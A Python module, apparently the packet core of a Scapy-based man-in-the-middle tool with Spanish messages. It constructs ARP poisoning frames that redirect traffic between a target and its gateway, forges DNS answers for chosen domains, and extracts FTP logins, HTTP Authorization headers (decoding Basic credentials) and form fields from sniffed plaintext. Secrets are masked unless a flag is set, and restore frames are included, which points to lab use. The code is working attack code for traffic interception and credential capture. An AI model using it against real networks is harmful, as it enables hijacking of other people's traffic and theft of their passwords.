"""Pure packet construction and bounded plaintext inspection."""
import base64
from ipaddress import IPv4Address
import re
from urllib.parse import parse_qsl, urlsplit
from .core import ToolError


def scapy_api():
    try:
        from scapy.all import ARP, DNS, DNSQR, DNSRR, Ether, IP, TCP, UDP, Raw, conf, AsyncSniffer, srp
    except ImportError as exc:
        raise ToolError('Falta Scapy: sudo apt install python3-scapy') from exc
    return locals()


def domain_name(name):
    name = name.strip().rstrip('.').encode('idna').decode('ascii').lower()
    if len(name) > 253 or not all(re.fullmatch(r'[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?', label)
                                 for label in name.split('.')):
        raise ToolError('Dominio inválido; usa nombres exactos, sin URL ni comodines.')
    return name


def parse_mappings(values):
    result = {}
    for value in values:
        try:
            name, address = value.split('=', 1)
            address = IPv4Address(address.strip())
            if address.is_multicast or address.is_unspecified or address == IPv4Address('255.255.255.255'):
                raise ValueError('IP no unicast')
            result[domain_name(name)] = str(address)
        except (ValueError, UnicodeError) as exc:
            raise ToolError('Formato DNS: dominio.test=192.168.1.146') from exc
    return result


def arp_frames(interface, target, target_mac, gateway, gateway_mac, restore=False):
    s = scapy_api()
    Ether, ARP = s['Ether'], s['ARP']
    gateway_claim = gateway_mac if restore else interface.mac
    target_claim = target_mac if restore else interface.mac
    return [
        Ether(src=gateway_claim, dst=target_mac) / ARP(op=2, psrc=gateway, pdst=target,
                  hwsrc=gateway_claim, hwdst=target_mac),
        Ether(src=target_claim, dst=gateway_mac) / ARP(op=2, psrc=target, pdst=gateway,
                  hwsrc=target_claim, hwdst=gateway_mac),
    ]


def dns_response(data, mappings):
    """Return an answer for mapped A/AAAA queries, otherwise None for forwarding."""
    s = scapy_api()
    try:
        query = s['DNS'](data)
        if query.qr or query.opcode != 0 or query.qdcount != 1 or query.qd.qclass != 1:
            return None, None
        name = query.qd.qname.decode('ascii').rstrip('.').lower()
        if name not in mappings or query.qd.qtype not in (1, 28):
            return None, None
        response = s['DNS'](id=query.id, qr=1, aa=0, ra=1, rd=query.rd, qd=query.qd)
        if query.qd.qtype == 1:
            response.an = s['DNSRR'](rrname=query.qd.qname, type='A', ttl=0, rdata=mappings[name])
        return bytes(response), {'domain': name, 'type': 'A' if query.qd.qtype == 1 else 'AAAA',
                                 'answer': mappings[name] if query.qd.qtype == 1 else 'NODATA'}
    except Exception:
        return None, None


def dns_failure(data):
    s = scapy_api()
    try:
        query = s['DNS'](data)
        return bytes(s['DNS'](id=query.id, qr=1, ra=1, rd=query.rd, rcode=2, qd=query.qd))
    except Exception:
        return None


def inspect_plaintext(data, port, show_secrets=False):
    """One TCP payload, at most 4 KiB. No TLS decryption or stream reassembly."""
    text = data[:4096].decode('utf-8', errors='replace')
    if port == 21:
        result = []
        for line in text.splitlines():
            match = re.match(r'^(USER|PASS)\s+(.+)$', line, re.I)
            if match:
                command, value = match.groups()
                result.append({'protocol': 'FTP', 'command': command.upper(),
                    'value': value if show_secrets or command.upper() == 'USER' else '[oculto]'})
        return result
    lines = text.split('\r\n')
    match = re.match(r'^(GET|POST|PUT|PATCH|DELETE|HEAD|OPTIONS) (\S+) HTTP/1\.[01]$', lines[0])
    if not match:
        return []
    method, url = match.groups()
    headers, _, body = text.partition('\r\n\r\n')
    fields = {}
    for line in headers.split('\r\n')[1:]:
        if ':' in line:
            key, value = line.split(':', 1)
            fields[key.lower()] = value.strip()
    # URL query strings may contain secrets too; default strips them.
    safe_url = url if show_secrets else urlsplit(url).path
    result = {'protocol': 'HTTP', 'method': method, 'path': safe_url, 'host': fields.get('host', ''),
              'authorization': '[presente, oculto]' if 'authorization' in fields else '', 'fields': {}}
    if show_secrets and 'authorization' in fields:
        result['authorization'] = fields['authorization']
        if fields['authorization'].lower().startswith('basic '):
            try:
                result['basic_decoded'] = base64.b64decode(fields['authorization'][6:], validate=True).decode('utf-8', 'replace')
            except (ValueError, UnicodeError):
                pass
    if 'application/x-www-form-urlencoded' in fields.get('content-type', '').lower():
        for key, value in parse_qsl(body, keep_blank_values=True, max_num_fields=100):
            result['fields'][key] = value if show_secrets else '[oculto]'
    return [result]
